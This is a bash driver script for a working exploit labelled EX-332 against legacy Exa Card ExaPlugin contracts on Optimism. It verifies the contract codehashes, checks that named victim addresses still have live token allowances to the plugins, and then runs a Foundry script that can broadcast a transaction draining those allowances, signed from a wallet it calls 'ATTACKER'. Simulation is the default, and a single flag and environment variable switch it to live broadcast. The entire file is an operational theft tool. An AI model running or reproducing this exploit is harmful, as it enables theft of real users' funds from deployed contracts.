#!/usr/bin/env bash
# EX-332 Exa Card legacy ExaPlugin hook() residual-allowance drain — Optimism (chain id 10)
# DEFAULT = DRY-RUN (simulation on fork; no signing/broadcast).
# Live broadcast requires: --broadcast AND CONFIRM_BROADCAST=YES_BROADCAST_EX332 AND PRIVATE_KEY in env.
# GO category: executable_within_budget. Needs only ~60 micro-USDC dust seed (0.00006 USDC) + ~0.0001 ETH gas on OP.
set -euo pipefail
cd "$(dirname "$0")"

MODE="dry-run"
if [[ "${1:-}" == "--broadcast" ]]; then MODE="broadcast"; shift || true; elif [[ "${1:-}" == "--dry-run" ]]; then shift || true; fi
: "${RPC_URL:?ABORT: export RPC_URL (Optimism JSON-RPC, chain id 10)}"
CHAIN_ID="$(cast chain-id --rpc-url "$RPC_URL")"
[[ "$CHAIN_ID" == "10" ]] || { echo "ABORT: RPC_URL chain id is $CHAIN_ID, expected 10 (Optimism)" >&2; exit 2; }

P1=0x96889Bcf91f24efb6D68Ce27638dE4f374c7E73F
P2=0xBeE265C71eDDAEFA035b6966d8F744261E5dd182
P3=0x9aac010e4EE770168182A4a65E07aab36b1cA526
h1="$(cast keccak "$(cast code "$P1" --rpc-url "$RPC_URL")")"
h2="$(cast keccak "$(cast code "$P2" --rpc-url "$RPC_URL")")"
h3="$(cast keccak "$(cast code "$P3" --rpc-url "$RPC_URL")")"
[[ "${h1,,}" == "0xe9c92a9f1ef5f56829d2fecb4811414a0191a44cbc0f85ccfad0fa5820dc47a1" ]] || { echo "ABORT: plugin1 codehash changed: $h1" >&2; exit 2; }
[[ "${h2,,}" == "0x4108f1a1fb3b8a978ecbcc79a3e6c24f912a0e6a4922865f03da714d55498078" ]] || { echo "ABORT: plugin2 codehash changed: $h2" >&2; exit 2; }
[[ "${h3,,}" == "0xd61c89bb56640fc66fbc1711d18ec5d8fe8b338f3b6b1b6ca97e2659310155b2" ]] || { echo "ABORT: plugin3 codehash changed: $h3" >&2; exit 2; }

# At least one known victim residual allowance must still be live (otherwise likely already drained/copycat).
MKT_WETH=0xc4d4500326981eacD020e20A81b1c479c161c7EF
MKT_OP=0xa430A427bd00210506589906a71B54d6C256CEdb
A1="$(cast call "$MKT_WETH" 'allowance(address,address)(uint256)' 0x564f83A36281006ccEfbfFA0Aa0309a56997A8b6 "$P1" --rpc-url "$RPC_URL" | awk '{print $1}')"
A2="$(cast call "$MKT_OP" 'allowance(address,address)(uint256)' 0xe0343A38c58a75fB41C6862e908CAa6c56540777 "$P1" --rpc-url "$RPC_URL" | awk '{print $1}')"
[[ "${A1:-0}" != "0" || "${A2:-0}" != "0" ]] || { echo "ABORT: sampled victim allowances are already 0 (drained); nothing to extract" >&2; exit 2; }
echo "Preflight OK: chain=10 plugins=$P1,$P2,$P3 codehashes_match sampledAllowanceWETH=$A1 sampledAllowanceOP=$A2"

if [[ "$MODE" == "broadcast" ]]; then
  [[ "${CONFIRM_BROADCAST:-}" == "YES_BROADCAST_EX332" ]] || { echo "ABORT: live broadcast requires CONFIRM_BROADCAST=YES_BROADCAST_EX332" >&2; exit 2; }
  : "${PRIVATE_KEY:?ABORT: export PRIVATE_KEY locally for broadcast (never put it in a file)}"
  SUBMIT_RPC="${PRIVATE_RPC_URL:-$RPC_URL}"
  SUB_CHAIN="$(cast chain-id --rpc-url "$SUBMIT_RPC")"
  [[ "$SUB_CHAIN" == "10" ]] || { echo "ABORT: submit RPC chain id $SUB_CHAIN != 10" >&2; exit 2; }
  ATTACKER="$(cast wallet address --private-key "$PRIVATE_KEY")"
  USDC_BAL="$(cast call 0x0b2C639c533813f4Aa9D7837CAf62653d097Ff85 'balanceOf(address)(uint256)' "$ATTACKER" --rpc-url "$SUBMIT_RPC" | awk '{print $1}')"
  [[ "${USDC_BAL:-0}" -ge 60 ]] || { echo "ABORT: attacker $ATTACKER needs >=60 micro-USDC (0.00006 USDC) dust; current=$USDC_BAL. Swap tiny ETH to USDC on Optimism first." >&2; exit 2; }
  echo "BROADCAST ENABLED via configured submit RPC. attacker=$ATTACKER usdcDust=$USDC_BAL (seeding 51/6/3 micro-USDC to P1/P2/P3)."
  forge script script/Execute.s.sol:Execute --rpc-url "$SUBMIT_RPC" --broadcast --slow -vvvv
else
  echo "DRY-RUN: simulating on fork with local collector seed (no signing/broadcast)."
  export SIMULATE_SEED=1
  if [[ -n "${FORK_BLOCK:-}" ]]; then
    forge script script/Execute.s.sol:Execute --rpc-url "$RPC_URL" --fork-block-number "$FORK_BLOCK" -vvvv
  else
    forge script script/Execute.s.sol:Execute --rpc-url "$RPC_URL" -vvvv
  fi
fi
